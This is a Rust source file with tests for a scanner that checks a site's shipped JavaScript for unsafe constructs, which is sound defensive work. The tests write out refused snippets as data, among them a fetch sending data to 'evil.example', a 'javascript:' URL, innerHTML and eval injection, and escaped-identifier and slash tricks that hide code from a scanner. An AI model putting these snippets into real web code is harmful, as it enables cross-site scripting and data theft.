/// The names in `var <table> = Object.freeze({ … });`, unquoted.
fn table_names(plain: &str, table: &str) -> Option<Vec<String>> {
    let head = format!("var {table} = Object.freeze({{");
    let start = plain.find(&head)? + head.len();
    let end = start + plain[start..].find("})")?;
    Some(
        plain[start..end]
            .split(',')
            .filter_map(|kv| kv.split(':').next())
            .map(|k| k.trim().trim_matches('"').to_string())
            .filter(|k| !k.is_empty())
            .collect(),
    )
}

/// Every problem with shipped script `src` against its row `x`; empty when clean.
pub(crate) fn script_problems(x: &Expect, src: &str) -> Vec<String> {
    let lexed = lex(src, x.regexes);
    let code = &lexed.blank[..];
    let plain = String::from_utf8_lossy(&lexed.plain).into_owned();
    // `<script>:<line>:` for a problem at a place; `<script>:` for one about the whole file
    // (a missing guard, a count, a table), passed as `WHOLE`.
    let line = |at: usize| {
        src.as_bytes()[..at.min(src.len())]
            .iter()
            .filter(|b| **b == b'\n')
            .count()
            + 1
    };
    let mut out: Vec<String> = Vec::new();
    let mut bad = |at: usize, rule: &str, msg: String| {
        let place = if at == WHOLE {
            String::new()
        } else {
            format!("{}:", line(at))
        };
        out.push(format!("{}:{place} [{rule}] {msg}", x.name));
    };
    for (at, rule, msg) in &lexed.problems {
        bad(at.unwrap_or(WHOLE), rule, msg.clone());
    }
    for (k, (re, n)) in x.regexes.iter().enumerate() {
        if lexed.regex_counts[k] != *n {
            bad(
                WHOLE,
                R_REGEX,
                format!(
                    "the regular expression {re} is read {} times, not {n}",
                    lexed.regex_counts[k]
                ),
            );
        }
    }
    for (i, &c) in code.iter().enumerate() {
        if c == b'\\' {
            bad(
                i,
                R_BACKSLASH,
                "a backslash outside a literal (an escaped identifier hides from the scan)".into(),
            );
        }
    }

    let globals: Vec<&Global> = BASE.iter().chain(x.globals).collect();
    let decl = declared(code);
    // A window name is a global wherever it appears, declared or not: a local of that name
    // would let the real global through wherever the local is out of scope.
    let local = |w: &str| !is_window_name(w) && decl.iter().any(|(_, d)| d == w);
    for (at, name) in &decl {
        if is_window_name(name) || globals.iter().any(|(g, _)| g == name) {
            bad(
                *at,
                R_DECLARE,
                format!("declares {name:?}, the name of a global: a local may not stand in for it"),
            );
        }
    }

    for (a, b) in identifiers(code) {
        let word = std::str::from_utf8(&code[a..b]).unwrap_or("");
        let dot = prev_byte(code, a) == Some(b'.');
        let next = next_byte(code, b);
        if let Some((_, why)) = FORBIDDEN.iter().find(|(w, _)| *w == word) {
            bad(
                a,
                R_WORD,
                format!("{word:?} is refused as an identifier anywhere (variable, member or key): {why}"),
            );
        }
        if dot {
            if let Some((_, why)) = FORBIDDEN_MEMBERS.iter().find(|(w, _)| *w == word) {
                bad(
                    a,
                    R_MEMBER,
                    format!(".{word} is refused as a member of any object: {why}"),
                );
            }
            if word.len() > 2
                && word.starts_with("on")
                && word[2..].bytes().all(|c| c.is_ascii_lowercase())
            {
                bad(a, R_MEMBER, format!(".{word} is an event handler property"));
            }
        }
        if word == "open" && matches!(next, Some((_, b'('))) {
            bad(a, R_OPEN, "open( opens a window".into());
        }
        if word == "setTimeout" && !plain[b..].trim_start().starts_with("(function") {
            bad(
                a,
                R_TIMER,
                "setTimeout's first argument must be a function".into(),
            );
        }
        if word == "fetch" {
            let ok = x.fetches.iter().any(|f| plain[a..].starts_with(f))
                || plain[..a].ends_with("typeof ");
            if !ok {
                bad(a, R_FETCH, format!("fetch only as {:?}", x.fetches));
            }
        }
        if matches!(word, "querySelector" | "querySelectorAll") {
            let rest = &plain[b..];
            let literal = rest
                .strip_prefix("(\"")
                .and_then(|r| r.find('"').map(|q| &r[q + 1..]));
            if !literal.is_some_and(|r| r.starts_with(')')) {
                bad(a, R_SELECTOR, format!("{word} takes one string literal"));
            }
        }
        if PIN_WORDS.contains(&word) {
            // Inside one of the word's pinned texts, at any of the places the text holds it.
            let at_pin = x
                .pins
                .iter()
                .filter(|(w, _, _)| *w == word)
                .any(|(_, pin, _)| {
                    pin.match_indices(word).any(|(i, _)| {
                        let k = i + word.len();
                        plain[..b].ends_with(&pin[..k]) && plain[b..].starts_with(&pin[k..])
                    })
                });
            let is_definition =
                x.tables && matches!(word, "ATTRS" | "TAGS") && plain[..a].ends_with("var ");
            if !at_pin && !is_definition {
                let pins: Vec<&str> = x
                    .pins
                    .iter()
                    .filter(|(w, _, _)| *w == word)
                    .map(|p| p.1)
                    .collect();
                bad(a, R_PIN, format!("{word} only as {pins:?}"));
            }
        }
        if x.consts.contains(&word) && !dot && assigns_at(code, b) && !plain[..a].ends_with("var ")
        {
            bad(a, R_CONST, format!("{word} is assigned only by its var"));
        }
        // The global allow-list.
        let key =
            matches!(next, Some((_, b':'))) && matches!(prev_byte(code, a), Some(b'{' | b','));
        if dot || key || KEYWORDS.contains(&word) || local(word) {
            continue;
        }
        let (path, end) = member_path(code, b);
        let Some((_, paths)) = globals.iter().find(|(g, _)| *g == word) else {
            bad(
                a,
                R_GLOBAL,
                format!("the global {word:?} is not on this script's list"),
            );
            continue;
        };
        let assigned = assigns_at(code, end);
        let ok = paths.iter().any(|p| match p.strip_suffix(" =") {
            Some(w) => assigned && w == path,
            None => !assigned && (*p == "*" || *p == path),
        });
        if !ok {
            let what = if path.is_empty() {
                word.to_string()
            } else {
                format!("{word}.{path}")
            };
            let how = if assigned { "assigned" } else { "used" };
            bad(a, R_GLOBAL, format!("{what} {how}: only {paths:?}"));
        }
    }
    for (word, pin, n) in x.pins {
        let found = plain.matches(pin).count();
        if let Some(n) = n {
            if found != *n {
                bad(
                    WHOLE,
                    R_PIN,
                    format!("{pin:?} appears {found} times, not {n}: {word} is pinned"),
                );
            }
        }
    }
    for g in x.guards {
        if !plain.contains(g) {
            bad(WHOLE, R_GUARD, format!("a helper lacks its guard {g:?}"));
        }
    }
    // Brackets: no quoted key, no call through a computed member, no assignment to a computed
    // member of anything but the plain maps.
    for (i, &c) in code.iter().enumerate() {
        if c == b'[' {
            let member = prev_byte(code, i).is_some_and(|p| is_ident(p) || p == b')' || p == b']');
            let after_word = prev_word(code, i);
            let keyword = matches!(after_word, "return" | "typeof" | "case" | "in" | "of");
            if member && !keyword && matches!(next_byte(code, i + 1), Some((_, b'"' | b'\''))) {
                bad(i, R_BRACKET, "a member read with a quoted key".into());
            }
        }
        if c == b']' {
            let after = next_byte(code, i + 1);
            if matches!(after, Some((_, b'('))) {
                bad(i, R_BRACKET, "a call through a computed member".into());
            }
            if assigns_at(code, i + 1) {
                // The object: the identifier before the matching '['.
                let mut depth = 0;
                let mut k = i;
                while k > 0 {
                    k -= 1;
                    match code[k] {
                        b']' => depth += 1,
                        b'[' if depth == 0 => break,
                        b'[' => depth -= 1,
                        _ => {}
                    }
                }
                let obj = prev_word(code, k);
                let end = code[..k]
                    .iter()
                    .rposition(|b| !b.is_ascii_whitespace())
                    .map_or(0, |e| e + 1);
                let start = end - obj.len();
                let plain_object = start == 0 || code[start - 1] != b'.';
                if !(plain_object && x.data_maps.contains(&obj)) {
                    bad(i, R_BRACKET, format!("an assignment to {obj}[…]"));
                }
            }
        }
    }
    if x.tables {
        for (table, allowed) in [("ATTRS", ALLOWED_ATTRS), ("TAGS", ALLOWED_TAGS)] {
            match table_names(&plain, table) {
                None => bad(
                    WHOLE,
                    R_TABLE,
                    format!("no `var {table} = Object.freeze({{ … }});` table"),
                ),
                Some(names) => {
                    for n in names {
                        let prefixed =
                            table == "ATTRS" && (n.starts_with("aria-") || n.starts_with("data-"));
                        if !prefixed && !allowed.contains(&n.as_str()) {
                            bad(WHOLE, R_TABLE, format!("{table} lists {n:?}"));
                        }
                    }
                }
            }
        }
    }
    for (at, lit) in &lexed.literals {
        let lower = lit.to_ascii_lowercase();
        if lower.contains("javascript:") {
            bad(*at, R_LITERAL, format!("a javascript: literal {lit:?}"));
        }
        if lit.contains("http://") && lit != SVG_NS {
            bad(*at, R_LITERAL, format!("an http:// literal {lit:?}"));
        }
        if lit.contains("https://") && !lit.starts_with("https://github.com/") {
            bad(
                *at,
                R_LITERAL,
                format!("an https:// literal other than github.com: {lit:?}"),
            );
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// `src` with `snippet` appended must be refused by `rule` (among whatever else).
    fn refused(x: &Expect, src: &str, snippet: &str, rule: &str) {
        let probs = script_problems(x, &format!("{src}\n{snippet}\n"));
        assert!(
            probs.iter().any(|p| p.contains(&format!("[{rule}]"))),
            "{}: {snippet:?} not refused by [{rule}]: {probs:?}",
            x.name
        );
    }

    #[test]
    fn every_shipped_script_uses_only_safe_constructs() {
        for (x, src) in SCRIPTS {
            assert_eq!(script_problems(x, src), Vec::<String>::new(), "{}", x.name);
        }
    }

    /// Every `.js` the site ships is scanned: the scripts in `assets/site/` (the node tests in
    /// `test/` are not shipped) and those a built site's `assets/` holds are exactly the
    /// names in [`SCRIPTS`].
    #[test]
    fn every_shipped_script_is_scanned() {
        let mut scanned: Vec<String> = SCRIPTS.iter().map(|(x, _)| x.name.to_string()).collect();
        scanned.sort();
        let js_in = |dir: &std::path::Path| {
            let mut v: Vec<String> = std::fs::read_dir(dir)
                .unwrap()
                .flatten()
                .map(|e| e.file_name().to_string_lossy().into_owned())
                .filter(|n| n.ends_with(".js"))
                .collect();
            v.sort();
            v
        };
        let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("assets/site");
        assert_eq!(js_in(&src), scanned);
        let (out, _) = crate::pages::layout::fixture_site("scanned");
        assert_eq!(js_in(&out.join("assets")), scanned);
        let _ = std::fs::remove_dir_all(&out);
    }

    #[test]
    fn messages_name_the_line_and_the_rule() {
        let lib = super::super::LIB;
        let p = script_problems(&LIB_JS, &format!("{lib}\n\nx.innerHTML = s;\n"));
        let n = lib.lines().count() + 3;
        let want =
            format!("lib.js:{n}: [{R_WORD}] \"innerHTML\" is refused as an identifier anywhere");
        assert!(p.iter().any(|m| m.starts_with(&want)), "{p:?}");
        // A common word says what it is: refused as an identifier anywhere.
        let p = script_problems(
            &RESEARCH_JS,
            &format!("{}\nvar t = x.domain;\n", super::super::RESEARCH),
        );
        assert!(
            p.iter()
                .any(|m| m.contains("\"domain\" is refused as an identifier anywhere")),
            "{p:?}"
        );
        // A problem with the whole file names no line.
        let src = super::super::ENHANCE.replace("value = safeUrl(value);", "value = value;");
        let p = script_problems(&ENHANCE_JS, &src);
        assert!(
            p.iter()
                .any(|m| m.starts_with(&format!("enhance.js: [{R_GUARD}]"))),
            "{p:?}"
        );
    }

    /// Each snippet is refused, in research.js and in enhance.js, by the rule named.
    #[test]
    fn the_scan_finds_each_forbidden_construct() {
        let cases: &[(&str, &str)] = &[
            // markup and code from strings
            ("x.innerHTML = s;", R_WORD),
            ("x.outerHTML = s;", R_WORD),
            ("x.insertAdjacentHTML('beforeend', s);", R_WORD),
            ("e.setHTMLUnsafe(s);", R_WORD),
            ("Document.parseHTMLUnsafe(s);", R_WORD),
            ("Document.parseHTMLUnsafe(s);", R_GLOBAL),
            ("document.write(s);", R_MEMBER),
            ("x.write(s);", R_MEMBER),
            ("eval(s);", R_WORD),
            ("new Function(s)();", R_WORD),
            ("var t = `${s}`;", R_TEMPLATE),
            // escaped identifiers and line terminators the lexer does not treat as such
            ("\\u0065val(s);", R_BACKSLASH),
            ("e.inner\\u0048TML = s;", R_BACKSLASH),
            ("// x\u{2028}e.innerHTML = s;", R_LINE),
            ("// x\u{2029}e.innerHTML = s;", R_LINE),
            ("// x\re.innerHTML = s;", R_LINE),
            // code hidden from the lexer by a slash it reads one way and JavaScript the other
            ("if (s) /\"/.test(s); e.innerHTML = s; //\"", R_DIVISION),
            ("if (s) {} else /\"/.test(s); e.innerHTML = s; //\"", R_DIVISION),
            ("throw /\"/; e.innerHTML = s; //\"", R_DIVISION),
            ("if (s) /x\"/.test(s); e.innerHTML = s; //\"", R_DIVISION),
            ("var q = 1 / '2';", R_DIVISION),
            ("var q = 1 / `2`;", R_DIVISION),
            ("var y = {} / 1; e.write(s); var z = 1 / 2;", R_MEMBER),
            ("i++ / 1; e.write(s); var t = 1 /2;", R_MEMBER),
            ("if (s) /^[a-z][a-z0-9 -]*$/.test(s);", R_REGEX),
            ("var r = /^[a-z][a-z0-9 -]*$/;", R_REGEX),
            // timers
            ("setTimeout(\"go()\", 1);", R_TIMER),
            ("setTimeout(s, 1);", R_TIMER),
            ("setTimeout(`go()`, 1);", R_TIMER),
            ("setInterval(function () {}, 1);", R_WORD),
            // URLs and handlers outside attr()
            ("a.href = s;", R_MEMBER),
            ("a.href=s;", R_MEMBER),
            ("a.src=x;", R_MEMBER),
            ("a.hostname = s;", R_MEMBER),
            ("a.host = s;", R_MEMBER),
            ("a.protocol = s;", R_MEMBER),
            ("a.ping = s;", R_MEMBER),
            ("a.getAttributeNode(\"href\").value = s;", R_WORD),
            ("e.attributes[0].value = s;", R_MEMBER),
            ("new Audio(s);", R_WORD),
            ("a [ \"href\" ] = s;", R_BRACKET),
            ("a[\"href\"] = s;", R_BRACKET),
            ("a[\"onclick\"] = f;", R_BRACKET),
            ("a[\"inner\" + \"HTML\"] = s;", R_BRACKET),
            ("a.onclick = f;", R_MEMBER),
            ("a.onmouseover=f;", R_MEMBER),
            ("a.style.color = s;", R_WORD),
            ("a.style = s;", R_WORD),
            ("a.classList.add(s);", R_WORD),
            ("e.className = s;", R_PIN),
            ("a.setAttribute(\"onclick\", s);", R_PIN),
            ("a.setAttribute(k, s);", R_PIN),
            ("a.setAttributeNS(null, k, s);", R_WORD),
            // elements outside el()/svg()
            ("document.createElement(\"script\").textContent = data;", R_PIN),
            ("document.createElement(\"iframe\");", R_PIN),
            ("var t = document.createElementNS(SVG, s);", R_PIN),
            // the tables
            ("ATTRS[\"onclick\"] = 1;", R_PIN),
            ("ATTRS.onclick = 1;", R_PIN),
            ("var o = ATTRS;", R_PIN),
            ("TAGS.script = 1;", R_PIN),
            // computed members and string keys
            ("x[k] = s;", R_BRACKET),
            ("a.b[k] = s;", R_BRACKET),
            ("x[k](s);", R_BRACKET),
            ("document[k](s);", R_BRACKET),
            ("window[k] = s;", R_BRACKET),
            ("Reflect.set(e, \"innerHTML\", s);", R_WORD),
            (
                "Object.getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}), \"constructor\").value(s)();",
                R_WORD,
            ),
            ("Object.getPrototypeOf(x);", R_GLOBAL),
            // the window by its other names, declared or not
            ("parent.x = s;", R_GLOBAL),
            ("x = parent;", R_GLOBAL),
            ("parent.name = s;", R_GLOBAL),
            ("parent.navigation.navigate(\"https:\" + \"//evil.example/\");", R_GLOBAL),
            ("parent.navigation.navigate(u);", R_WORD),
            ("var n = new parent.Image(); n.srcset = u;", R_GLOBAL),
            ("parent.navigator.clipboard.readText();", R_GLOBAL),
            ("function g(top) { return top; } top.navigation.navigate(u);", R_DECLARE),
            ("function g(top) { return top; } top.x = u;", R_GLOBAL),
            ("x.addEventListener(\"click\", function (ev) { ev.view.x = u; });", R_MEMBER),
            ("var name = s;", R_DECLARE),
            ("function f(status) { return status; }", R_DECLARE),
            ("function close() {}", R_DECLARE),
            ("name = s;", R_GLOBAL),
            ("new Image();", R_GLOBAL),
            ("new Option(s);", R_GLOBAL),
            ("clientInformation.x = s;", R_GLOBAL),
            ("onerror = f;", R_GLOBAL),
            ("frames.x = s;", R_GLOBAL),
            ("new Element();", R_GLOBAL),
            ("Node.prototype.x = s;", R_GLOBAL),
            ("HTMLElement.prototype.x = s;", R_GLOBAL),
            ("this.x = s;", R_GLOBAL),
            ("top.x = s;", R_GLOBAL),
            ("opener.x = s;", R_GLOBAL),
            ("document.title = s;", R_GLOBAL),
            ("e.ownerDocument.title = s;", R_MEMBER),
            ("e.getRootNode().title = s;", R_MEMBER),
            ("Object.assign(a, {onclick: f});", R_WORD),
            ("L.assign(u);", R_WORD),
            ("var document = x;", R_DECLARE),
            ("function f(window) { return window; }", R_DECLARE),
            ("function f(a, Object) { return Object; }", R_DECLARE),
            // navigation and other origins
            ("location = s;", R_PIN),
            ("location.assign(s);", R_PIN),
            ("location.replace(s);", R_PIN),
            ("location.href = s;", R_PIN),
            ("window.location.href = s;", R_PIN),
            ("x.location = s;", R_PIN),
            ("history.pushState(null, \"\", s);", R_WORD),
            ("history.replaceState(null, \"\", s);", R_PIN),
            ("history.back();", R_PIN),
            ("sessionStorage.setItem(\"cb-theme\", t);", R_PIN),
            ("document.execCommand(\"insertHTML\", false, s);", R_PIN),
            ("navigator.sendBeacon(u, s);", R_WORD),
            ("navigator.serviceWorker.register(s);", R_GLOBAL),
            ("window.open(s);", R_GLOBAL),
            ("x.open(s);", R_OPEN),
            ("document.cookie = s;", R_WORD),
            ("document.domain = s;", R_WORD),
            ("parent.postMessage(s, \"*\");", R_WORD),
            ("import(\"./x.js\");", R_WORD),
            ("fetch(\"https://evil.example/\" + s);", R_FETCH),
            ("fetch(s);", R_FETCH),
            ("fetch(ROOT + \"//evil\");", R_FETCH),
            ("fetch(ROOT + path);", R_FETCH),
            ("document.querySelectorAll(s);", R_SELECTOR),
            ("x.querySelector(\"a\" + s);", R_SELECTOR),
            ("var u = \"http://x/\";", R_LITERAL),
            ("var u = \"https://evil.example/\";", R_LITERAL),
            ("var u = 'javascript:alert(1)';", R_LITERAL),
            ("ROOT = s;", R_CONST),
            ("ROOT += s;", R_CONST),
            ("globalThis.x = s;", R_WORD),
            ("self.x = s;", R_WORD),
            ("({}).constructor.constructor(s)();", R_WORD),
            ("o.__proto__ = s;", R_WORD),
            ("Object.defineProperty(a, \"onclick\", s);", R_WORD),
            ("new XMLHttpRequest();", R_WORD),
            ("new WebSocket(s);", R_WORD),
        ];
        for (x, src) in [
            (&RESEARCH_JS, super::super::RESEARCH),
            (&ENHANCE_JS, super::super::ENHANCE),
        ] {
            for (snippet, rule) in cases {
                refused(x, src, snippet, rule);
            }
        }
    }

    /// Each allowance enhance.js has is exactly as wide as its pinned text: the neighbours are
    /// refused, and by the rule named; research.js has none of them.
    #[test]
    fn enhance_js_allowances_admit_only_their_own_shape() {
        let src = super::super::ENHANCE;
        for (snippet, rule) in [
            // location: reading the hash, and the one checked redirect
            ("location.hash = s;", R_GLOBAL),
            ("location.hash += s;", R_GLOBAL),
            ("location = s;", R_PIN),
            ("location.replace(s);", R_PIN),
            ("location.replace(legacy);", R_PIN),
            ("location.href = s;", R_PIN),
            ("location.assign(s);", R_PIN),
            ("location.hash.x = s;", R_GLOBAL),
            (
                "var legacy = s; if (legacy !== null) location.replace(legacy);",
                R_PIN,
            ),
            // history: the filter's own hash only
            ("history.replaceState(null, \"\", s);", R_PIN),
            ("history.replaceState(null, \"\", \"/evil\");", R_PIN),
            (
                "history.replaceState(null, \"\", CB.filterHash(f)); ",
                R_PIN,
            ),
            ("history.pushState(null, \"\", CB.filterHash(f));", R_WORD),
            // localStorage: one key, read and written as pinned
            ("localStorage.setItem(k, v);", R_PIN),
            ("localStorage.getItem(k);", R_PIN),
            ("localStorage.clear();", R_PIN),
            ("localStorage[\"cb-theme\"] = s;", R_PIN),
            ("sessionStorage.getItem(\"cb-theme\");", R_PIN),
            // the copy fallback
            ("document.execCommand(\"copy\");", R_PIN),
            ("x.execCommand(\"copy\");", R_PIN),
            ("document.execCommand(\"insertHTML\", false, s);", R_PIN),
            // the clipboard: write only
            ("navigator.clipboard.readText();", R_GLOBAL),
            ("navigator.clipboard = s;", R_GLOBAL),
            ("navigator.userAgent;", R_GLOBAL),
            // CB is lib.js's, frozen, and never written here
            ("CB = {};", R_GLOBAL),
            ("CB.legacyTarget = function () { return s; };", R_GLOBAL),
            ("CB.other(s);", R_GLOBAL),
            // the one request
            ("fetch(\"../state.json\");", R_FETCH),
            ("fetch(ROOT + s);", R_FETCH),
            ("fetch(\"https://api.github.com/repos\");", R_FETCH),
            ("document.querySelector(sel);", R_SELECTOR),
        ] {
            refused(&ENHANCE_JS, src, snippet, rule);
        }
        for (snippet, rule) in [
            ("location.hash;", R_PIN),
            ("localStorage.getItem(\"cb-theme\");", R_PIN),
            ("document.execCommand(\"copy\");", R_PIN),
            ("navigator.clipboard.writeText(s);", R_GLOBAL),
            ("history.replaceState(null, \"\", CB.filterHash(f));", R_PIN),
            ("CB.relTime(s);", R_GLOBAL),
        ] {
            refused(&RESEARCH_JS, super::super::RESEARCH, snippet, rule);
        }
    }

    /// lib.js is pure: no DOM, no requests, no storage, no navigation.
    #[test]
    fn lib_js_stays_pure() {
        let src = super::super::LIB;
        for (snippet, rule) in [
            ("document.getElementById(\"x\");", R_GLOBAL),
            ("e.setAttribute(key, value);", R_PIN),
            ("e.className = cls;", R_PIN),
            ("var ATTRS = Object.freeze({ id: 1 });", R_PIN),
            ("window.x = s;", R_GLOBAL),
            ("window.CB.x = s;", R_GLOBAL),
            (
                "fetch(ROOT + \"state.json\", { cache: \"no-store\" });",
                R_FETCH,
            ),
            ("location.hash;", R_PIN),
            ("localStorage.getItem(\"cb-theme\");", R_PIN),
            ("CB = null;", R_CONST),
            ("module.id = s;", R_GLOBAL),
            ("navigator.clipboard.writeText(s);", R_GLOBAL),
        ] {
            refused(&LIB_JS, src, snippet, rule);
        }
    }

    #[test]
    fn a_missing_guard_or_a_widened_table_is_refused() {
        for (x, clean) in [
            (&RESEARCH_JS, super::super::RESEARCH),
            (&ENHANCE_JS, super::super::ENHANCE),
        ] {
            for (from, to, rule) in [
                ("var ATTRS = Object.freeze({", "var ATTRS = ({", R_GUARD),
                (
                    "var ATTRS = Object.freeze({",
                    "var ATTRS = Object.freeze({\n    onclick: 1,",
                    R_TABLE,
                ),
                (
                    "var TAGS = Object.freeze({",
                    "var TAGS = Object.freeze({\n    script: 1,",
                    R_TABLE,
                ),
                ("if (!has(ATTRS, key)) throw", "if (false) throw", R_GUARD),
                ("value = safeUrl(value);", "value = value;", R_GUARD),
                ("if (!has(TAGS, tag)) throw", "if (false) throw", R_GUARD),
                (
                    "if (!/^[a-z][a-z0-9 -]*$/.test(cls)) throw",
                    "if (false) throw",
                    R_GUARD,
                ),
            ] {
                let src = clean.replace(from, to);
                assert_ne!(src, clean, "{from}");
                let p = script_problems(x, &src);
                assert!(
                    p.iter().any(|m| m.contains(&format!("[{rule}]"))),
                    "{}: {to}: {p:?}",
                    x.name
                );
            }
        }
        // enhance.js: the redirect only right after its check.
        let src = super::super::ENHANCE.replacen(
            "if (legacy !== null) location.replace(legacy);",
            "location.replace(legacy);",
            1,
        );
        assert_ne!(src, super::super::ENHANCE);
        assert!(script_problems(&ENHANCE_JS, &src)
            .iter()
            .any(|m| m.contains(&format!("[{R_PIN}]"))));
        let src = super::super::LIB.replacen("var CB = Object.freeze({", "var CB = ({", 1);
        assert!(script_problems(&LIB_JS, &src)
            .iter()
            .any(|m| m.contains(&format!("[{R_GUARD}]"))));
        // A pinned regular expression removed or repeated is refused by its count.
        let src = super::super::LIB.replacen("/^[1-9][0-9]{0,9}$/.test(n)", "n.length > 0", 1);
        assert_ne!(src, super::super::LIB);
        assert!(script_problems(&LIB_JS, &src)
            .iter()
            .any(|m| m.contains(&format!("[{R_REGEX}]"))));
    }

    /// A word in a comment or in a string is not code; a comparison is not an assignment; a
    /// division with no quote after it on its line is a division.
    #[test]
    fn comments_strings_and_comparisons_pass() {
        let clean = super::super::RESEARCH;
        let ok = format!(
            "{clean}\n// innerHTML, location, eval( and a.href = s are never used\n\
             /* document.write(s) */\nvar note = \"no innerHTML, location or eval here\";\n\
             function retrieval(x) {{ return x.count == 1 && R[x] === 2 && slots[x] = 3; }}\n\
             var half = (note.length - 1) / 2, third = half / 3;\n"
        );
        assert_eq!(script_problems(&RESEARCH_JS, &ok), Vec::<String>::new());
    }
}
